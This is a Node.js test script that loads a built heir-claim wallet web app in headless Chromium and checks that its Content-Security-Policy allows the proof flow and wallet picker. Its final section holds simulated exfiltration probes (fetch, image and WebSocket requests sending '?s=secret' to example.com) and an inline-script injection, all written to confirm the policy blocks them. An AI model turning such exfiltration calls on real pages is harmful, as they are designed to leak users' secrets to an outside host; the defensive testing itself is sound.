// Manual gate: loads the BUILT app (with its Content-Security-Policy) in headless Chromium and checks that
//   1. the heir flow still works under the policy: the kit is read and the proof is built and checked;
//   2. the wallet picker opens without a policy violation;
//   3. what an injected script would try is refused: sending data to another host (fetch, image, WebSocket), inline script.
// Needs `npm run build` first, Chromium, Node 22+, and a plan whose claims are open (the test plan from
// scripts/e2e-heir-browser.sh). It sends nothing: it stops at the review step, before any signature or claim.
//
//   node scripts/browser-csp.mjs <plan.json> <plan id> <heir index> <registry id>
import { execFileSync, spawn } from 'node:child_process';
import { createServer } from 'node:http';
import { existsSync, mkdtempSync, readFileSync, rmSync, statSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { extname, join, normalize } from 'node:path';
import { fileURLToPath } from 'node:url';
import { envelope, kitContents } from '../../tools/seal/seal.mjs';

const [planFile, planId, heirIndex, registry] = process.argv.slice(2);
const root = fileURLToPath(new URL('../../', import.meta.url));
const dist = join(root, 'app/dist');
const tree = join(root, 'tools/heir-tree/target/release/heir-tree');
const chromium = process.env.CHROMIUM || '/usr/bin/chromium';
const dir = mkdtempSync(join(tmpdir(), 'colofon-browser-csp-'));
const kids = []; let server;
process.on('exit', () => { for (const k of kids) { try { k.kill('SIGKILL'); } catch {} } server?.close(); rmSync(dir, { recursive: true, force: true }); });
const types = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.css': 'text/css', '.wasm': 'application/wasm', '.json': 'application/json', '.woff2': 'font/woff2', '.svg': 'image/svg+xml', '.zkey': 'application/octet-stream' };

if (!/Content-Security-Policy/.test(readFileSync(join(dist, 'app/index.html'), 'utf8'))) { console.log(JSON.stringify({ ok: false, error: 'dist/app/index.html has no policy: run npm run build without COLOFON_NO_CSP' })); process.exit(1); }
server = createServer((req, res) => {
  let file = join(dist, normalize(decodeURIComponent((req.url || '/').split('?')[0])));
  if (!file.startsWith(dist)) { res.writeHead(403); return res.end(); }
  if (existsSync(file) && statSync(file).isDirectory()) file = join(file, 'index.html');
  if (!existsSync(file)) { res.writeHead(404); return res.end(); }
  res.writeHead(200, { 'Content-Type': types[extname(file)] || 'application/octet-stream' }); res.end(readFileSync(file));
}).listen(5197, '127.0.0.1');

const plan = JSON.parse(readFileSync(planFile, 'utf8'));
const recipient = plan.heirs[Number(heirIndex)].recipient;
execFileSync(tree, ['input', '--plan', planFile, '--heir', heirIndex, '--recipient', recipient, '--out', join(dir, 'input.json')], { stdio: 'pipe' });
const kitText = envelope(kitContents(plan, Number(heirIndex), JSON.parse(readFileSync(join(dir, 'input.json'), 'utf8')), { contract: registry, network: 'testnet' }));

kids.push(spawn(chromium, ['--headless=new', '--no-sandbox', '--disable-gpu', '--remote-debugging-port=9335', `--user-data-dir=${join(dir, 'profile')}`, 'about:blank'], { stdio: 'ignore' }));
const until = async (fn, what, ms = 60000) => { const end = Date.now() + ms; for (;;) { try { const v = await fn(); if (v) return v; } catch {} if (Date.now() > end) { console.log(JSON.stringify({ ok: false, error: `timed out waiting for ${what}`, violations })); process.exit(1); } await new Promise(r => setTimeout(r, 400)); } };
const violations = [];
const page = await until(async () => (await (await fetch('http://127.0.0.1:9335/json')).json()).find(t => t.type === 'page'), 'Chromium');
const ws = new WebSocket(page.webSocketDebuggerUrl);
await new Promise((ok, no) => { ws.onopen = ok; ws.onerror = no; });
let id = 0; const waiting = new Map();
ws.onmessage = m => {
  const d = JSON.parse(m.data);
  if (d.id && waiting.has(d.id)) { waiting.get(d.id)(d); waiting.delete(d.id); }
  else if (d.method === 'Log.entryAdded' && /Content Security Policy|Refused to/i.test(d.params.entry.text)) violations.push({ at: Date.now(), text: d.params.entry.text.slice(0, 160), url: d.params.entry.url });
  else if (d.method === 'Runtime.consoleAPICalled' && /Content Security Policy|Refused to/i.test(d.params.args.map(a => a.value ?? a.description ?? '').join(' '))) violations.push({ at: Date.now(), text: d.params.args.map(a => a.value ?? a.description).join(' ').slice(0, 160) });
};
const cdp = (method, params = {}) => new Promise(ok => { const n = ++id; waiting.set(n, ok); ws.send(JSON.stringify({ id: n, method, params })); });
const evaluate = async expression => (await cdp('Runtime.evaluate', { expression, returnByValue: true, awaitPromise: true })).result?.result?.value;
const clickButton = re => evaluate(`(() => { const b = [...document.querySelectorAll('button')].find(x => ${re}.test(x.textContent) && !x.disabled); if (!b) return false; b.click(); return true; })()`);
await cdp('Runtime.enable'); await cdp('Log.enable'); await cdp('Page.enable');

const out = { checks: {} };
// 1. heir flow under the policy
await cdp('Page.navigate', { url: `http://127.0.0.1:5197/app/#tela=parte&plano=${planId}` });
await until(() => evaluate(`!!document.getElementById('heir-kit-text') && !document.getElementById('heir-kit-text').disabled`), 'the heir screen with claims open', 90000);
await evaluate(`document.getElementById('heir-kit-text').closest('details').open = true; document.getElementById('heir-kit-text').value = ${JSON.stringify(kitText)}; true`);
await until(() => clickButton(/Gerar minha prova|Build my proof/), 'the build button');
const t0 = Date.now();
await until(() => evaluate(`/Você vai receber|You will receive/.test(document.body.innerText) || /não gerou|did not produce|não passou|did not pass/.test(document.body.innerText)`), 'the proof and review step', 180000);
const body = await evaluate('document.body.innerText');
out.proofMs = Date.now() - t0;
out.checks.heirProofUnderPolicy = /Você vai receber|You will receive/.test(body);
out.violationsDuringHeirFlow = violations.map(v => v.text);

// 2. wallet picker
await evaluate(`location.hash = '#tela=conta'; true`);
await new Promise(r => setTimeout(r, 1500));
const beforePicker = violations.length;
out.pickerClicked = await clickButton(/Conectar carteira|Connect wallet/);
await new Promise(r => setTimeout(r, 5000));
out.pickerText = await evaluate(`document.body.innerText.slice(-260).replace(/\\s+/g, ' ')`);
out.walletPickerOpened = /Albedo|xBull|Varial|LOBSTR/i.test(out.pickerText || '') && /Stellar Wallets Kit/i.test(out.pickerText || '');
out.checks.walletPickerOpensWithoutViolation = out.pickerClicked === true && out.walletPickerOpened && violations.length === beforePicker;
out.violationsDuringPicker = violations.slice(beforePicker).map(v => v.text);

// 3. what an injected script would try
const probe = (name, code) => evaluate(`(async () => { try { ${code}; return 'ALLOWED'; } catch (e) { return 'blocked: ' + String(e.message || e).slice(0, 60); } })()`).then(r => { out.checks[name] = String(r).startsWith('blocked'); out[name] = r; });
await probe('exfilFetchBlocked', `await fetch('https://example.com/?s=secret', { mode: 'no-cors' })`);
// No eval probe: DevTools evaluation is exempt from the policy, so it would prove nothing. The policy has no
// 'unsafe-eval' (test/csp.test.ts) and the heir flow above ran under it, so the app does not need eval.
await probe('inlineScriptBlocked', `window.__ran = false; const s = document.createElement('script'); s.textContent = 'window.__ran = true'; document.head.appendChild(s); if (window.__ran) return 'ran'; throw new Error('did not run')`);
out.exfilImageBlocked = await evaluate(`new Promise(res => { const i = new Image(); i.onload = () => res('ALLOWED'); i.onerror = () => res('blocked'); i.src = 'https://example.com/x.png?s=secret'; setTimeout(() => res('blocked (timeout)'), 6000); })`);
out.checks.exfilImageBlocked = String(out.exfilImageBlocked).startsWith('blocked');
out.checks.exfilWebSocketBlocked = String(await evaluate(`new Promise(res => { try { const w = new WebSocket('wss://example.com/'); w.onopen = () => res('ALLOWED'); w.onerror = () => res('blocked'); setTimeout(() => res('blocked (timeout)'), 5000); } catch { res('blocked'); } })`)).startsWith('blocked');

out.ok = Object.values(out.checks).every(Boolean);
out.totalViolations = violations.length;
console.log(JSON.stringify(out, null, 1));
process.exit(out.ok ? 0 : 1);
